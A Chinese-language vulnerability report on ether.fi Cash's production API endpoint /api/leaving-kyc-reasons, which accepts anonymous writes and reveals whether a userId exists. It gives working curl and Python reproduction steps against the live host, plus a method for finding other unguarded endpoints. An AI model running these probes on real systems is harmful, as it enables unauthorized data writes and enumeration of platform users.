# ether.fi Cash POST /api/leaving-kyc-reasons 无鉴权写入 + userId 存在性 oracle

## 一句话

生产 cash-api 的记录「KYC 退订原因」接口 `POST /api/leaving-kyc-reasons` 没有挂会话守卫，也不校验 body 里的 userId 是否等于会话用户，匿名即可向任意已存在 userId 写入一条 KYC 记录；同时 201/400 的差分把 userId 是否存在直接暴露出来。

## 前置条件

| 项 | 要求 |
|---|---|
| 身份 | 无。不需要 Cookie / Authorization / X-Active-User |
| 依赖 | 一个 UUID 形态的 userId（自控账号 UUID 用于验证写入，随机 UUID 用于观测 400 分支） |
| 网络 | 直连 `production.cash-api.aws.ether.fi`；`requests` 要 `trust_env=False`，`curl` 要 `--noproxy '*'`，否则走代理会被 www 的 Vercel Checkpoint 挡成 429 |
| UA | 用分配值即可，无特殊要求 |

## 前端线索（为什么 userId 可被任意指定）

打包产物里的调用点把 userId 当普通入参直接透传：

```js
// utils
leaveKycQuestionnaire(e, a) {
  await API_INSTANCE.post("/leaving-kyc-reasons", { userId: e, reason: a });
}
```

后端拿到 `userId` 后未见与会话身份做一致性比对。

## 复现

### 1) 存在性 oracle（随机 UUID，零副作用）

```bash
curl --noproxy '*' -s -i -X POST \
  'https://production.cash-api.aws.ether.fi/api/leaving-kyc-reasons' \
  -H 'Content-Type: application/json' \
  -d '{"userId":"5e2b8c41-9a7d-4c1e-8f00-000000000005","reason":"probe"}'
```

```http
HTTP/1.1 400 Bad Request
Content-Type: application/json

{"message":"User not found","error":"Bad Request","statusCode":400}
```

### 2) 匿名写入（自控账号 UUID）

```bash
curl --noproxy '*' -s -i -X POST \
  'https://production.cash-api.aws.ether.fi/api/leaving-kyc-reasons' \
  -H 'Content-Type: application/json' \
  -d '{"userId":"<SELF_USERID>","reason":"probe-self-a"}'
```

```http
HTTP/1.1 201 Created
Content-Type: application/json

{"ok":true}
```

同一条请求带上合法会话（Cookie `session_<uid>=<token>` + `X-Active-User`）也是 201 —— 即该接口完全没做身份区分，不是「登录用户顺带可以」。

### 3) BFF 面复核

```bash
curl --noproxy '*' -s -i -X POST \
  'https://www.ether.fi/app/cash/api/leaving-kyc-reasons' \
  -H 'Content-Type: application/json' \
  -d '{"userId":"<SELF_USERID>","reason":"probe-self-a"}'
# -> HTTP 201 {"ok":true}
```

BFF 只做转发，不做会话/归属校验，所以修复必须落在 cash-api 本体。

### 4) python 脚本（对照三态）

```python
import json, uuid, requests

S = requests.Session()
S.trust_env = False           # 不走代理，避免 Vercel 429
BASE = "https://production.cash-api.aws.ether.fi"
P = "/api/leaving-kyc-reasons"

def post(uid, reason="probe"):
    body = {"userId": uid, "reason": reason}
    r = S.post(BASE + P, json=body, timeout=20,
               headers={"Content-Type": "application/json"})
    return r.status_code, r.text

print("random  :", post(str(uuid.uuid4())))   # 期望 400 User not found
print("self    :", post("<SELF_USERID>"))     # 期望 201 {"ok":true}
print("no-key  :", post("<SELF_USERID>", "")) # 期望 500 Database Error
```

## 判据

| 回显 | 含义 |
|---|---|
| `201 {"ok":true}` | 端点无会话门；该 userId 存在，且写入成功 |
| `400 {"message":"User not found",...,"statusCode":400}` | userId 不存在 → 存在性 oracle 的另一半 |
| `500 {"error":"Database Error"}` | 缺 userId/reason 字段，请求已进入 DB 层（反证前面没鉴权中间件拦） |
| `401 {"message":"Session required"}` | 该环境已补会话门，说明修复了 |
| `404 Cannot GET/POST ...` | 路由不存在（域名/环境换错），不是绕过失败 |

## 判读注意事项

- **oracle 需要格式基线**：先发一个格式合法的随机 UUID 拿 400「User not found」作为基线；若发大写/非 UUID 形态也 400，但文案可能是参数校验错误，两者不能混判。
- **写入副作用不可撤销**：只用自控账号的 userId 证明可控性；探 oracle 用随机 UUID。
- **横向定位同类端点**：在同一批 NestJS handler 里，匿名请求普通端点一律 401 `Session required`。哪个端点匿名不是 401，就是漏挂 guard 的候选；再对它的 body 里所有 *Id 字段做「自己 / 他人 / 随机」三发对照，看是否做归属校验。

## 影响

- 未授权写入：可向任意已存在用户的 KYC 退订原因记录追加数据（数据污染 / 业务风控决策被影响）。
- 免鉴权枚举：以 201/400 差分批量判定 UUID 是否为平台真实用户（UUID 不可枚举本身限制了规模，故定级 low）。
- 未观察到读回通道（GET 同路径 404），因此不是直接的隐私读取，也不能单独推到账号接管。
